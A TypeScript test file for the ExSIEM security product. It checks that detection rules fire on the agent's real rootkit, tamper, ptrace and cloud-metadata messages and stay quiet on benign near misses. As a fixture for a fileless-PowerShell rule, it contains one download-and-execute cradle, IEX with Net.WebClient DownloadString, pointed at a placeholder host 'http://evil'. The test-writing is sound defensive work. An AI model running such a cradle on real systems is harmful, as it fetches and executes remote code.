/**
 * The rules that watch OUR OWN agent must fire on what it really says.
 *
 * WHAT WAS WRONG. tools/audit-agent-rule-coverage.ts runs every message the
 * ExSIEM agent can emit past every shipped rule. 43 of 72 reached no rule at
 * all. Among them: a process visible in /proc that `ps` denies, a listening
 * socket in /proc/net that `ss` denies, the agent's own config being edited on
 * disk, and the agent being killed by something the service manager cannot
 * account for. The agent looked, found it, shipped it, stored it — and nothing
 * turned it into an alert. Rootkit detection that reaches a log row and stops
 * is not rootkit detection.
 *
 * WHAT THIS ASSERTS, and why in this shape:
 *
 *   1. The messages come from `templates()` in the audit tool, which READS
 *      agent/*.js at test time. A hand-copied string here would keep passing
 *      after someone rewords the agent and the rule quietly stopped matching —
 *      exactly the failure this file exists to prevent.
 *
 *   2. The regexes are compiled by _compileRuleRegexForTests, which is the
 *      production safeRegex. A pattern the ReDoS shape gate rejects compiles
 *      fine under a test's own `new RegExp` and never fires in production, so a
 *      test with its own compiler passes on a rule that is already dead.
 *
 *   3. Every rule carries a NEAR MISS: a message that must NOT match. A rule
 *      broad enough to catch the attack and every benign neighbour gets muted
 *      by the analyst in week one, which leaves less coverage than none. The
 *      managed-restart case is the sharpest: the agent emits nearly the same
 *      sentence on a normal `systemctl restart`, and only the tail differs.
 */

// A PLACEHOLDER, not a database. Several server modules reach server/db, which
// throws at IMPORT time when DATABASE_URL is unset, and this gate runs in the
// DB-free `typecheck-and-tests` lane. Nothing here opens a connection.
//
// The server imports below are DYNAMIC for the same reason: ESM hoists every
// static import above this assignment, so one static server import is enough to
// reach server/db before the placeholder is set — which is why the line alone
// was not sufficient where it already existed.
process.env.DATABASE_URL = process.env.DATABASE_URL || "postgresql://t:t@localhost:5432/t";

import { readFileSync } from "fs";
import { join } from "path";

let passed = 0;
let failed = 0;
const fails: string[] = [];
function ok(cond: boolean, label: string): void {
  if (cond) { passed++; console.log(`  ✅ ${label}`); }
  else { failed++; fails.push(label); console.log(`  ❌ ${label}`); }
}

process.env.SESSION_SECRET ||= "x".repeat(48);
process.env.FIELD_ENCRYPTION_KEY ||= "x".repeat(64);
process.env.EXSIEM_OFFLINE ||= "true";

type SeedRule = {
  name: string;
  conditions: Array<{ field: string; operator: string; value: string }>;
  outputSeverity: string;
  mitreTechniqueIds: string[];
  isEnabled?: boolean;
};

/**
 * Evaluate one shipped rule against one message, using the production regex
 * compiler. Returns null when a condition's pattern was REJECTED by the shape
 * gate — a distinct outcome from "did not match", because it means the rule can
 * never fire for anyone.
 */
function matches(rule: SeedRule, message: string, compile: (p: string) => RegExp | undefined): boolean | null {
  for (const c of rule.conditions) {
    if (c.field !== "message") continue; // these rules are message-only by construction
    if (c.operator === "regex" || c.operator === "not_regex") {
      const rx = compile(c.value);
      if (!rx) return null;
      const hit = rx.test(message);
      if (c.operator === "regex" ? !hit : hit) return false;
    } else if (c.operator === "contains") {
      if (!message.toLowerCase().includes(c.value.toLowerCase())) return false;
    } else if (c.operator === "not_contains") {
      if (message.toLowerCase().includes(c.value.toLowerCase())) return false;
    } else {
      throw new Error(`unhandled operator ${c.operator} in rule "${rule.name}"`);
    }
  }
  return true;
}

/**
 * Each case pins one rule to one thing the agent can see.
 *
 * `agentModule` + `find` locate the real message in agent/ source rather than
 * restating it. `nearMiss` is the message that must NOT fire the rule, with
 * `why` explaining what it would cost if it did.
 */
/**
 * The `category` each module stamps on its events. This is the field the
 * promotion path keys on, and misreading it is what produced four duplicate
 * rules — so the value is CHECKED against agent/ source below, not trusted.
 */
const AGENT_CATEGORY_BY_MODULE: Record<string, string> = {
  "exsiem-selfprotect": "agent-tamper",
  "exsiem-cloudmeta": "cloud",
};

const CASES: Array<{
  rule: string;
  agentModule: string;
  find: RegExp;
  nearMiss: string;
  why: string;
}> = [
  {
    rule: "ExSIEM Agent Configuration Modified On The Endpoint",
    agentModule: "exsiem-selfprotect",
    find: /local agent-config\.json changed/i,
    nearMiss: "Agent self-protection: server-pushed configuration applied — agent-config.json rewritten from policy",
    why: "every legitimate config push rewrites that file; alerting on it makes the rule useless",
  },
  {
    rule: "ExSIEM Agent Stopped Outside Service Management",
    agentModule: "exsiem-selfprotect",
    find: /received .{0,20}stop signal.{0,20}UNEXPECTED/i,
    nearMiss: "Agent self-protection: received SIGTERM stop signal (managed / expected stop)",
    why: "the SAME sentence on a normal systemctl restart — only the tail differs, and a critical alert on every restart is how a detection gets turned off",
  },
  {
    rule: "ExSIEM Agent Previous Run Ended Without Clean Shutdown",
    agentModule: "exsiem-selfprotect",
    find: /previous run terminated unexpectedly/i,
    nearMiss: "Agent self-protection: previous run shut down cleanly — marker present",
    why: "the clean case must not fire the unclean rule",
  },
  {
    rule: "Cloud Instance Metadata Reachable Without a Session Token (IMDSv1)",
    agentModule: "exsiem-cloudmeta",
    find: /IMDSv1 ENABLED/i,
    nearMiss: "Cloud posture: EC2 instance i-0abc has IMDSv2 required (HttpTokens=required)",
    why: "the CORRECT posture must not raise the finding for the wrong one",
  },
];

async function main(): Promise<void> {
  console.log("\n═══════════════════════════════════════════════════════════════");
  console.log("  Rules over the ExSIEM agent's own telemetry");
  console.log("═══════════════════════════════════════════════════════════════");

  const { OUT_OF_BOX_RULES } = await import("../server/outOfBoxRules");
  const { _compileRuleRegexForTests } = await import("../server/realtimePipeline");
  const compile = _compileRuleRegexForTests as (p: string) => RegExp | undefined;
  const byName = new Map<string, SeedRule>();
  for (const r of OUT_OF_BOX_RULES as unknown as SeedRule[]) byName.set(r.name, r);

  const { templates } = await import("../tools/audit-agent-rule-coverage");
  const tmpl = templates();

  // ── Control: the compiler must be able to reject ────────────────────────
  // If _compileRuleRegexForTests returned a RegExp for everything, the "rule
  // can never fire" check below would be decorative. Prove it says no to a
  // pattern the shape gate exists to stop.
  ok(compile("(a+)+$") === undefined,
    "control: the production regex compiler REJECTS a catastrophic pattern (so 'rule can never fire' is a real check)");
  ok(compile("(?i)Rootcheck: process PID \\d+") instanceof RegExp,
    "control: the production regex compiler ACCEPTS an ordinary pattern (so a rejection below means something)");

  for (const c of CASES) {
    const rule = byName.get(c.rule);
    if (!rule) {
      ok(false, `rule "${c.rule}" exists in the shipped library`);
      continue;
    }
    ok(rule.isEnabled !== false, `"${c.rule}" ships ENABLED (a disabled rule protects nobody)`);

    // The real message, read out of agent/ source at test time.
    const hit = tmpl.find((t) => t.module === c.agentModule && c.find.test(t.text));
    if (!hit) {
      ok(false, `agent/${c.agentModule}.js still emits a message matching ${c.find} ` +
        `(if the agent was reworded, this rule has stopped matching it)`);
      continue;
    }

    const verdict = matches(rule, hit.text, compile);
    if (verdict === null) {
      ok(false, `"${c.rule}" has a regex the ReDoS shape gate REJECTS — the rule can never fire in production`);
      continue;
    }
    ok(verdict === true, `"${c.rule}" fires on what the agent really emits: ${hit.text.slice(0, 78)}`);

    const nm = matches(rule, c.nearMiss, compile);
    ok(nm === false, `"${c.rule}" does NOT fire on the near miss — ${c.why}`);
  }

  // ── ONE event, ONE alert ────────────────────────────────────────────────
  //
  // An agent event has TWO routes to an alert, and the audit tool measures only
  // the first:
  //
  //   1. a correlation rule matching its message, and
  //   2. direct promotion on its CATEGORY and LEVEL, in
  //      agentDetectionAlerts.classifyAgentDetection, with no rule involved.
  //
  // So "no rule matches this message" does not mean "no alert is raised". Four
  // rules were written against that misreading — for rootcheck's hidden process
  // and hidden socket, the kernel ptrace attach and the kernel BPF load — and
  // each raised a SECOND alert on an event already alerted on, at the four
  // highest severities the agent produces. They are withdrawn.
  //
  // This asserts the invariant rather than the removal: for every case above,
  // the event must NOT also promote. A future rule written for a promoted
  // category fails here instead of quietly doubling an analyst's queue.
  {
    const { classifyAgentDetection, AGENT_DETECTION_CATEGORIES } =
      await import("../server/agentDetectionAlerts");

    // Control first. If classifyAgentDetection returned null for everything,
    // every "does not also promote" below would pass vacuously — which is
    // exactly the reading error this block exists to catch.
    const promoted = classifyAgentDetection(
      { category: "rootcheck", level: "error", source: "rootcheck",
        message: "Rootcheck: process PID 31337 visible in /proc but hidden from ps — possible rootkit",
        metadata: { check: "hidden-process", mitre: "T1014" } } as any,
      "agent-1", "t1",
    );
    ok(promoted !== null,
      "control: a rootcheck hidden-process event DOES promote to an alert without any rule (so the checks below are not vacuous)");
    ok(promoted?.severity === "critical",
      `control: and it promotes as CRITICAL, not high — T1014 is on the escalation list, and the finding now carries it (got ${promoted?.severity})`);

    for (const c of CASES) {
      const hit = tmpl.find((t) => t.module === c.agentModule && c.find.test(t.text));
      if (!hit) continue; // already reported above
      const cat = AGENT_CATEGORY_BY_MODULE[c.agentModule];
      ok(cat !== undefined, `the test knows which category ${c.agentModule} emits`);
      // Checked, not assumed: if the module is reworded to a category that IS
      // promoted, this rule silently becomes a duplicate and the next assertion
      // would still pass against a stale table.
      const modSrc = readFileSync(join(process.cwd(), "agent", `${c.agentModule}.js`), "utf8");
      ok(new RegExp(`category:\\s*["']${cat}["']`).test(modSrc),
        `agent/${c.agentModule}.js really does stamp category "${cat}" on its events`);
      ok(!AGENT_DETECTION_CATEGORIES.has(cat),
        `"${c.rule}" is the ONLY route to an alert — category "${cat}" is not promoted, so this rule does not double-alert`);
    }
  }

  // ── The two NEW signals that do not already promote ──────────────────────
  //
  // The endpoint agent's injection/fileless/WMI findings ALREADY promote on
  // their category (rootcheck, persistence) with a technique attached, so a
  // correlation rule for those would be the duplicate this file exists to stop.
  // Two of the new signals do NOT promote, and only a rule reaches them:
  //
  //   • ptrace_scope 0 — rootcheck ships it at INFO with no technique, so
  //     classifyAgentDetection declines it (gate 2), even though "rootcheck"
  //     is a promoted category. The fate is COMPUTED here, not assumed.
  //   • a fileless PowerShell script block — winlog stamps "endpoint", which
  //     is neither promoted nor telemetry, so it is RULE-ONLY.
  {
    const { classifyAgentDetection } = await import("../server/agentDetectionAlerts");
    const winlog = (await import("module")).createRequire(import.meta.url)("../agent/exsiem-winlog.js");

    // 1) Yama ptrace_scope, from the agent's real wording (read from source).
    const scopeRule = byName.get("Linux Yama ptrace Restrictions Disabled");
    ok(!!scopeRule, `"Linux Yama ptrace Restrictions Disabled" ships in the library`);
    ok(scopeRule?.isEnabled !== false, "…ENABLED");
    const scopeMsg = tmpl.find((t) => t.module === "exsiem-rootcheck" && /ptrace_scope is 0/.test(t.text));
    ok(!!scopeMsg, "agent/exsiem-rootcheck.js still emits the ptrace_scope-0 finding this rule was written for");
    if (scopeRule && scopeMsg) {
      ok(matches(scopeRule, scopeMsg.text, compile) === true, `the rule fires on what the agent really emits: ${scopeMsg.text.slice(0, 70)}`);
      ok(matches(scopeRule, "Rootcheck: kernel.yama.ptrace_scope is 1 — restricted; only a parent may attach", compile) === false,
        "…and NOT on the healthy posture (scope 1), the near miss that would make it noise");
    }
    // Fate: info + no technique → not promoted, so the rule is the only route.
    const scopePromote = classifyAgentDetection(
      { category: "rootcheck", level: "info", source: "rootcheck",
        message: "Rootcheck: kernel.yama.ptrace_scope is 0 — any process may ptrace any other of the same user; set it to 1",
        metadata: { check: "ptrace-scope", value: 0 } } as any, "agent-1", "t1");
    ok(scopePromote === null,
      "the ptrace_scope-0 finding does NOT promote (info, no technique) — so a rule is the only route and this one does not double-alert");

    // 2) A fileless multi-part PowerShell script block, built by the REAL
    // winlog emitter so the message cannot drift out from under the rule.
    const sbRule = byName.get("PowerShell In-Memory Script Block Spanning Multiple Parts");
    ok(!!sbRule, `"PowerShell In-Memory Script Block Spanning Multiple Parts" ships in the library`);
    ok(sbRule?.isEnabled !== false, "…ENABLED");
    const CH = "Microsoft-Windows-PowerShell/Operational";
    const sb4104 = (rid: number, num: number, total: number, text: string, path = "") =>
      `<Event><System><Provider Name='Microsoft-Windows-PowerShell'/><EventID>4104</EventID><Level>5</Level>` +
      `<TimeCreated SystemTime='2026-09-18T05:00:0${rid % 10}.000Z'/><EventRecordID>${rid}</EventRecordID>` +
      `<Channel>${CH}</Channel><Computer>WIN-01</Computer></System><EventData>` +
      `<Data Name='MessageNumber'>${num}</Data><Data Name='MessageTotal'>${total}</Data>` +
      `<Data Name='ScriptBlockText'>${text}</Data><Data Name='ScriptBlockId'>SB1</Data>` +
      `<Data Name='Path'>${path}</Data></EventData></Event>`;
    const recs = winlog.parseEvents(sb4104(1, 1, 2, "IEX(New-Object Net.WebClient)") + sb4104(2, 2, 2, ".DownloadString('http://evil')"), CH);
    const plan = winlog.reassembleScriptBlocks(recs);
    const merged = plan.get(1).merged;
    const sbEvent = winlog.scriptBlockEvent(merged, winlog.scriptBlockOf(merged), "info");
    if (sbRule) {
      ok(matches(sbRule, sbEvent.message, compile) === true, `the rule fires on the reassembled in-memory block: ${sbEvent.message.slice(0, 74)}`);
      // Near miss 1: a single-part interactive command (part 1/1) — must not fire.
      const one = winlog.parseEvents(sb4104(9, 1, 1, "Get-Process"), CH);
      const oneEvent = winlog.scriptBlockEvent(one[0], winlog.scriptBlockOf(one[0]), "info");
      ok(matches(sbRule, oneEvent.message, compile) === false, "…and NOT on a single-part interactive command (an analyst would mute it otherwise)");
      // Near miss 2: a large block that came FROM A FILE — a module import, not fileless.
      const fromFile = winlog.parseEvents(sb4104(10, 1, 2, "part-a", "C:\\ops\\m.psm1") + sb4104(11, 2, 2, "part-b", "C:\\ops\\m.psm1"), CH);
      const fileEvent = winlog.scriptBlockEvent(fromFile[0], winlog.scriptBlockOf(winlog.reassembleScriptBlocks(fromFile).get(10).merged), "info");
      ok(matches(sbRule, fileEvent.message, compile) === false, "…nor on a large block backed by a script FILE (a module import, not fileless execution)");
    }
    // Fate: "endpoint" is neither promoted nor telemetry → rule-only.
    ok(classifyAgentDetection({ category: "endpoint", level: "info", source: "windows-eventlog", message: sbEvent.message, metadata: {} } as any, "agent-1", "t1") === null,
      "a windows-eventlog script-block event does NOT promote — the rule is its only route to an alert");
  }

  // ── The audit tool must AGREE ────────────────────────────────────────────
  // The cases above check the rules in isolation. This checks the claim the
  // commit actually makes: that these specific agent messages are no longer
  // uncovered. It reads the tool's own source so the two cannot drift into
  // disagreeing about which module is which.
  {
    const toolSrc = readFileSync(join(process.cwd(), "tools/audit-agent-rule-coverage.ts"), "utf8");
    ok(/export function templates/.test(toolSrc),
      "the audit tool exports templates(), so this test and the tool read the same agent source");
    ok(/Refusing to report coverage: these can never match/.test(toolSrc),
      "the audit tool still refuses to report a gap it cannot distinguish from its own extractor being broken");

    // The tool must IMPORT both category sets, never restate them. A copy that
    // drifts would resume reporting promoted events as gaps — which is what
    // produced four duplicate rules.
    ok(/await import\("\.\.\/server\/agentDetectionAlerts"\)/.test(toolSrc),
      "the audit tool reads AGENT_DETECTION_CATEGORIES from the module that owns it, not a copy");
    ok(/await import\("\.\.\/server\/routes"\)/.test(toolSrc),
      "the audit tool reads AGENT_TELEMETRY_CATEGORIES from the module that owns it, not a copy");

    // OTLP answers 401/405/413 with `res.end(JSON.stringify({ message: … }))`.
    // Those are what the receiver says to a caller, not telemetry, and the tool
    // used to file all eight as "agent telemetry no rule reacts to".
    const otlp = tmpl.filter((t) => t.module === "exsiem-otlp");
    ok(otlp.length === 0,
      `HTTP response bodies are not agent telemetry — exsiem-otlp contributes ${otlp.length} templates (want 0)`);
    ok(!tmpl.some((t) => /OTLP receiver requires a valid token|OTLP payload too large/.test(t.text)),
      "specifically, the 401 and 413 response bodies are no longer counted as events");
  }

  console.log("\n═══════════════════════════════════════════════════");
  console.log(`  Agent-telemetry rules: ${passed} passed, ${failed} failed`);
  console.log("═══════════════════════════════════════════════════");
  if (failed > 0) {
    console.log("\nFailures:\n  - " + fails.join("\n  - "));
    console.log("\nA rule over the agent's own telemetry is the only detection an");
    console.log("operator is guaranteed to have. When one of these stops matching,");
    console.log("the endpoint keeps reporting and the alert simply never arrives.");
    process.exit(1);
  }
  console.log("\n✅ the agent's rootkit and tamper signals reach a rule.");
}

main().then(() => process.exit(0)).catch((e) => { console.error(e); process.exit(1); });
